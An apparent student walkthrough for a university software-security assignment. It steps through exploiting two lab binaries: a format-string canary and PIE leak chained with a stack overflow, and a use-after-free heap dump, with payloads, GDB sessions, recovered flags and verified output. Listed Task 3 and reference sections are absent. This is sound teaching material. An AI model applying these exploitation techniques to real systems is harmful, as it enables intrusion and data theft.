# COMP3355 Assignment 2 — Software Security: Bug-Hunt Walkthrough

Step-by-step instructions to **find** each vulnerability with the supplied binaries, the exact
inputs to type, and what you should see. Everything below was executed inside the
`comp3355` Docker container (Ubuntu 24.04, x86-64, glibc 2.39, pwntools + pwndbg).

> Work on **discovery**, not on the report. Each bug has the same shape:
> **recon → trigger with inputs → confirm in GDB → explain**.

---

## Contents

- [0. Start the environment](#0-start-the-environment)
- [1. Task 1 — SecureAI MathOracle](#1-task-1--secureai-mathoracle)
- [2. Task 2 — MindVault](#2-task-2--mindvault)
- [3. Task 3 — Secure Casino](#3-task-3--secure-casino)
- [4. Quick reference](#4-quick-reference)

---

## 0. Start the environment

On macOS (Docker Desktop must be running):

```bash
open -a Docker            # if the daemon is not up yet
cd /Users/misango/codechest/COMP3355/Software_Security_2
./run_in_env.sh           # starts container `comp3355` and drops you in /workspace/assignment
```

Manual equivalent:

```bash
docker start comp3355
docker exec -it -w /workspace/assignment comp3355 bash
```

Check the toolchain:

```bash
pwd                                    # /workspace/assignment
python3 -c "from pwn import *; print('pwntools ok')"
export TERM=xterm                      # silences the _curses setupterm warning
```

### Two environment gotchas

1. **`gdb` is aliased to a broken pwndbg wrapper** in this image:
   `ModuleNotFoundError: No module named 'pwndbginit'`.
   Use **`\gdb`** (or `/usr/bin/gdb`) instead. The backslash bypasses the alias and plain
   `gdb` still auto-loads pwndbg through `/root/.gdbinit`, so `heap`, `tcachebins`,
   `telescope` and `vis-heap-chunks` all work.
   Permanent fix: `echo 'alias gdb=/usr/bin/gdb' >> ~/.bashrc && source ~/.bashrc`.
2. **Run every binary from its own task directory.** `flag.txt` and `profile.dat` are opened
   with relative paths (`./flag.txt`, `./profile.dat`).

---

## 1. Task 1 — SecureAI MathOracle

```bash
cd /workspace/assignment/task1_secureAI_mathoracle
```

### Step 1.1 — Recon: what are we attacking?

```bash
file mathoracle
pwn checksec ./mathoracle
nm mathoracle | grep -E ' (main|chat|feedback|fermat|banner)$'
```

Expected (verified):

```text
mathoracle: ELF 64-bit LSB pie executable, x86-64 ... with debug_info, not stripped

Arch:     amd64-64-little
RELRO:    Full RELRO
Stack:    Canary found
NX:       NX enabled
PIE:      PIE enabled

0000000000001384 T banner
0000000000001416 T chat
000000000000130c T feedback
0000000000001249 T fermat
0000000000001567 T main
```

Two facts to notice:

- **Canary + PIE + NX**: a plain "jump to stack" won't work; you must leak the canary and a
  code address, then return into existing code.
- **`fermat` exists but nothing calls it** — that is the "function that is never called
  normally" the task asks you to reach. It prints `flag.txt` (`mathoracle.c:13-21`).

### Step 1.2 — Recon: map the vulnerable function

```bash
objdump -d --no-show-raw-insn mathoracle | sed -n '/<chat>:/,/^$/p' | sed -n '1,55p'
```

Key lines of the verified output (annotated):

```text
141e: sub    $0x1b0,%rsp          ; frame = 0x1b0 bytes
1425: mov    %fs:0x28,%rax
142e: mov    %rax,-0x8(%rbp)      ; stack canary at rbp-0x8
1456: movl   $0xa,-0x1a0(%rbp)    ; user.balance = 10
1474: lea    -0x1b0(%rbp),%rax    ; user.name  (16 bytes)
147b: mov    $0x20,%edx           ; read() reads 0x20 = 32 bytes  <-- BUG 1
1488: call   read@plt
14e0: lea    -0x190(%rbp),%rax    ; fb[128]
14ea: call   feedback
14fe: lea    -0x110(%rbp),%rax    ; content[256]
1505: mov    $0x160,%edx          ; read() reads 0x160 = 352 bytes <-- BUG 3
1512: call   read@plt
```

Bug 1 is visible already: `struct account` says `char name[16]; int balance;`
(`mathoracle.c:8-11`) but `read(0, user.name, 0x20)` (`mathoracle.c:53`) writes **32** bytes,
so bytes 16-19 overwrite `balance` (which sits at `name + 16`).

### Step 1.3 — Trigger Bug 1: overwrite `balance` with 0

Inputs = 16 filler bytes + 4 zero bytes (`p32(0)`), sent as raw bytes:

```bash
python3 -c 'import sys; sys.stdout.buffer.write(b"A"*16+b"\x00"*4)' | ./mathoracle | tail -6
```

Expected (verified):

```text
Your name: Welcome, AAAAAAAAAAAAAAAA
Your balance: 0
You have no credit, and you can only leave feedback.
Now you can ask me any math problems, and I will answer you.
Thinking...
Sorry, you don't have enough credit to use our AI system.
```

`balance == 0` is what unlocks `feedback(fb)` (`mathoracle.c:57-60`) — i.e. Bug 1 is the
*entry point* to Bug 2.

### Step 1.4 — Confirm the struct layout in GDB

`read()` takes 32 bytes, so make the probe input exactly 32 bytes: 16 filler + 4 zero bytes
(balance) + 12 more filler so the next `read()` gets your format string.

```bash
python3 -c 'open("/tmp/in1.txt","wb").write(b"A"*16+b"\x00"*4+b"C"*12+b"hello\n"+b"BBBB\n")'

\gdb -q ./mathoracle
```

Inside GDB:

```gdb
b *chat+0x77                 # first instruction after read(0, user.name, 0x20)
run < /tmp/in1.txt
p/x $rbp
x/24bx $rbp-0x1b0            # user.name then user.balance
p/d *(int*)($rbp-0x1a0)      # balance
p (char*)($rbp-0x1b0)        # name as a C string
```

Verified output:

```text
$1 = 0x7ffd19fc2340
0x7ffd19fc2190: 0x41 ... x16
0x7ffd19fc21a0: 0x00 0x00 0x00 0x00 0x43 0x43 0x43 0x43
$2 = 0
$3 = 0x7ffd19fc2190 'A' <repeats 16 times>
```

Interpretation: `0x41` × 16 = `name`, the next four `0x00` are `balance`, everything after is
`fb[]` (the feedback buffer, which lives at `chat_rbp-0x190`).

### Step 1.5 — Find Bug 2: unsafe `printf`

`mathoracle.c:29` is a bare `printf(fb);` with attacker-controlled `fb`. Confirm in the
disassembly:

```bash
objdump -d --no-show-raw-insn mathoracle | sed -n '/<feedback>:/,/^$/p'
```

```text
132d: call read@plt            ; read(0, fb, 120) -- the read happens FIRST
134b: lea  ...  ,%rax
135a: call printf@plt          ; printf("Your feedback: ")
136b: call printf@plt          ; printf(fb)  <-- BUG 2
```

Note the ordering: `feedback()` **reads your bytes before** it prints `Your feedback: `.
When scripting, send the format string *before* waiting for that prompt, or you deadlock.

### Step 1.6 — Probe argument positions with `%N$p`

Save as `probe_fmt.py`:

```python
#!/usr/bin/env python3
from pwn import *

context.log_level = "error"

p = process("./mathoracle")

# Stage 1: 16 bytes fill name[], next 4 bytes set balance = 0
p.recvuntil(b"Your name: ")
p.send(b"A" * 16 + p32(0))

# Stage 2: feedback() read()s before printing, so send now
p.recvuntil(b"you can only leave feedback.\n")
p.sendline(b".".join(b"%%%d$p" % i for i in range(60, 72)))

# Stage 3: parse the leaked words
p.recvuntil(b"Your feedback: ")
line = p.recvline().strip()
for i, v in zip(range(60, 72), line.split(b".")):
    print(f"  %{i}$p = {v.decode()}")
p.close()
```

Run it:

```bash
python3 probe_fmt.py
```

Verified output (addresses change per run because ASLR is on):

```text
  %60$p = 0x1
  %61$p = (nil)
  %62$p = 0x55b6e79ead80
  %63$p = 0x7f5748d51000
  %64$p = 0x7ffc54af82e0
  %65$p = 0x730c3b0a8f860800     <-- stack canary (ends in 00)
  %66$p = 0x7ffc54af82f0
  %67$p = 0x55b6e79e85b5         <-- code pointer (PIE range 0x55..)
  %68$p = 0x7ffc54af8390
  %69$p = 0x7f5748b231ca
  %70$p = 0x7ffc54af8340
  %71$p = 0x7ffc54af8418
```

So: **`%65$p` = canary** and **`%67$p` = return address back into `main`**.

### Step 1.7 — Cross-check the same values in GDB

```bash
python3 -c 'open("/tmp/in.txt","wb").write(b"A"*16+b"\x00"*4+b"C"*12+b"%65$p.%67$p\n"+b"BBBB\n")'

\gdb -q ./mathoracle
```

```gdb
b *feedback+0x5f             # the call printf(fb)
run < /tmp/in.txt
x/12gx $rbp+0x1a0
continue
```

Verified output:

```text
0x7fff9f7bf960 (rbp+0x1a0): 0x000055f959ef0d80  0x00007fdf6586f000
0x7fff9f7bf970 (rbp+0x1b0): 0x00007fff9f7bf980  0xb62dda3f74a2fd00   <- canary @ rbp+0x1b8 = arg 65
0x7fff9f7bf980 (rbp+0x1c0): 0x00007fff9f7bf990  0x000055f959eee5b5   <- chat ret @ rbp+0x1c8 = arg 67
...
Your feedback: 0xb62dda3f74a2fd00.0x55f959eee5b5
```

Why those positions: after `feedback()` builds its frame, `chat`'s canary and saved return
address are still on the stack above `feedback`'s frame, and `%N$p` indexes them directly.

### Step 1.8 — Turn the leak into addresses

```bash
python3 -c 'from pwn import *; e = ELF("./mathoracle"); print("fermat off =", hex(e.symbols["fermat"]))'
# fermat off = 0x1249
```

The leaked return address is `main+0x4e` (`0x15b5`) — the instruction after `call chat` in
`main`. Therefore:

```text
PIE base    = leaked_ret - 0x15b5
fermat_addr = PIE base + 0x1249
```

### Step 1.9 — Measure Bug 3 (second overflow) distances

`content[256]` is at `chat_rbp-0x110`; the canary is at `chat_rbp-0x8`.

```bash
\gdb -q ./mathoracle
```

```gdb
b *chat+0x101            # instruction right after read(0, content, 0x160)
run
# at "Your name:"        type: AAAAAAAAAAAAAAAA
# at the math prompt     type: 42
x/gx $rbp-0x8            # canary
x/gx $rbp+8              # saved return address of chat()
p/x $rbp-0x110           # content[]
p/x ($rbp-0x8)-($rbp-0x110)   # 0x108 = 264 bytes of padding
```

So the payload for Bug 3 is:

```text
264 bytes filler  +  8-byte canary  +  8-byte saved rbp  +  8-byte fermat address
= 288 bytes, sent to read(0, content, 0x160)
```

### Step 1.10 — Run the full chain

```bash
python3 exploit.py
```

Verified:

```text
[+] Return addr (main+0x4e): 0x55b295af25b5
[+] PIE base:    0x55b295af1000
[+] fermat():    0x55b295af2249
[+] Canary:      0x3949a0e6f7fa2c00
[+] Sending overflow (288 bytes)
MARGIN NOTE RECOVERED: HKU{0v3rfl0w_th3_n4m3_f0rm4t_th3_st4ck}
[+] FLAG FOUND!
```

---

## 2. Task 2 — MindVault

```bash
cd /workspace/assignment/task2_mindvault_memory_clinic
```

### Step 2.1 — Recon

```bash
file mindvault
pwn checksec ./mindvault
nm mindvault | grep -E ' (main|store|show|forget|infer|banner)$'
```

Protections (verified): `Canary found`, `NX enabled`, `PIE enabled`, Full RELRO.
Source facts to keep in mind (`mindvault.c`):

```c
#define MAXNOTES  8
#define NOTE_SIZE 96      // every memory is exactly this big (chunk 0x70)
#define MAXDUMP   512

struct note {
    long len;             // first 8 bytes of the chunk: how much to show
    char data[];          // the memory itself
};
```

Menu:

```text
[ 1:store  2:read  3:delete  4:infer  0:exit ]
```

### Step 2.2 — Play it normally first

```bash
./mindvault
```

Inputs:

```text
1
hello
2
0
0
```

Expected:

```text
> content: Stored as memory 0.
[ 1:store  2:read  3:delete  4:infer  0:exit ]
> index: hello
[ 1:store  2:read  3:delete  4:infer  0:exit ]
> MindVault forgets everything. Except what it doesn't.
```

### Step 2.3 — Find Bug 1: use-after-free

Source: `mindvault.c:81`

```c
free(mem[idx]);                    // freed... but are we really letting go?
puts("Memory deleted. It's gone forever. Trust us.");
```

There is **no `mem[idx] = NULL`**, so the menu still accepts that index afterwards
(`show()` only checks `!mem[idx]`, `mindvault.c:54`).

Trigger with inputs (store → delete → read the same index):

```text
1
AAAA
3
0
2
0
0
```

Expected: instead of an empty note, a **512-byte heap dump** is printed (verified; it may
contain NULs/newlines, so use `| cat -v` to read it):

```bash
printf '1\nAAAA\n3\n0\n2\n0\n0\n' | ./mindvault | cat -v | tail -4
```

Why it dumps at all: after `free()`, the first 8 bytes of the user area (`n->len`) are the
tcache `fd`. On this image (glibc 2.39, safe-linking) even a lone free stores
`chunk_addr >> 12`, which is a huge positive number, so `len > 0` and `len > MAXDUMP` →
clamped to **512**.

### Step 2.4 — Confirm the tcache fields in GDB

Input file: two stores, two deletes, then enter `show`:

```bash
printf '1\nAAAA\n1\nBBBB\n3\n0\n3\n1\n2\n' > /tmp/in2.txt

\gdb -q ./mindvault
```

```gdb
b show
run < /tmp/in2.txt
p mem[0]
p mem[1]
x/4gx mem[0]
x/4gx mem[1]
p/x *(long*)mem[1]      # this is now n->len
p (char*)mem[1]+8       # this is where show() starts dumping
```

Verified output (addresses vary):

```text
$1 = (struct note *) 0x559b277492a0
$2 = (struct note *) 0x559b27749310
0x559b277492a0: 0x0000000559b27749  0x44ac4de2248d8eaa
0x559b27749310: 0x0000559e7ec6e5e9  0x44ac4de2248d8eaa
$3 = 0x559e7ec6e5e9
$4 = 0x559b27749318 "..."
```

- offset **0** = encoded `fd` (the next tcache chunk) → becomes `n->len`
- offset **8** = tcache `key` (double-free detection) → becomes the first bytes of `n->data`

`show()` then does `write(1, n->data, len)` with `len` clamped to 512
(`mindvault.c:59-66`).

### Step 2.5 — Find Bug 2: double free detection

Inputs: store, delete index 0, delete index 0 again:

```bash
printf '1\nAAAA\n3\n0\n3\n0\n' | ./mindvault
```

Verified:

```text
> content: Stored as memory 0.
> index: Memory deleted. It's gone forever. Trust us.
> index: free(): double free detected in tcache 2
```

(The trailing `2` is part of glibc's fixed message string, not a bin number. glibc detects the
second `free()` by comparing the chunk's `key` field at offset 8 with the per-thread
`tcache_key`; on a match it aborts. Quote the message verbatim in the report.)

### Step 2.6 — Find Bug 3: 512-byte cap does not limit distance

`MAXDUMP` caps the **number of bytes written**, not how far the read reaches from
`n->data`. The classified line is produced by `infer()` into a `malloc(64)` chunk
(`mindvault.c:87-93`), and the note chunks are `0x70` (96+8 rounded), so an operation order
that places the secret chunk right after a freed note lets the 512-byte dump reach it.

Verified typed inputs (this exact sequence leaks the flag):

```text
4          <- infer #1: warm-up; classified chunk is orphaned high on the heap
1
AAAA
1
BBBB
3
0
3
1
4          <- infer #2: secret chunk is carved right after note B
2
1          <- read the FREED note 1 (dangling pointer) -> 512-byte dump
0
```

One-liner version:

```bash
printf '4\n1\nAAAA\n1\nBBBB\n3\n0\n3\n1\n4\n2\n1\n0\n' | ./mindvault | grep -a "TOP SECRET"
```

Verified:

```text
TOP SECRET: HKU{fr33d_bu7_n07_f0rg0773n}
```

Heap arithmetic for the report:

```text
note chunk      = 0x70  (0x10 header + 0x60 user area: 8-byte len + 96-byte data)
secret chunk    = 0x50  (0x10 header + 0x40 user area, malloc(64))
note B user     = B
note B data     = B + 8
secret user     = B + 0x70
offset into dump= (B + 0x70) - (B + 8) = 0x68 = 104  < 512
```

### Step 2.7 — Inspect the heap layout for the screenshots

```bash
printf '1\nAAAA\n1\nBBBB\n3\n0\n3\n1\n4\n2\n1\n0\n' > cmd.txt
\gdb -q -x inspect.gdb ./mindvault
```

`inspect.gdb` stops at `infer()` (after both frees) and then at `show()`. Useful commands
at each stop:

```gdb
heap
vis-heap-chunks
tcachebins
x/4gx mem[1]
p mem[0]
p mem[1]
```

Verified `tcachebins` output (two 0x70 chunks, LIFO):

```text
tcachebins
0x70 [  2]:  0x55a9541d7310 —▸ 0x55a9541d72a0 ◂— 0
0x1e0 [  1]: 0x55a9541d73d0 ◂— 0
0x55a929b75040 <mem>: 0x000055a9541d72a0  0x000055a9541d7310
```

There is also a ready-made text capture for the report:

```bash
bash ../Report/capture_heap_layout.sh
```

### Step 2.8 — Run the full attack

```bash
python3 exploit.py
```

Verified:

```text
[*] Trying order 0: ['infer', 'store0', 'store1', 'forget0', 'forget1', 'infer', 'show1']
[+] SUCCESS (order 0): TOP SECRET: HKU{fr33d_bu7_n07_f0rg0773n}
```

> The warm-up `infer` (order 0) makes the attack portable across glibc versions; on this
> image the simpler order also works, which is why the typed sequence above succeeds.

<!-- APPEND -->


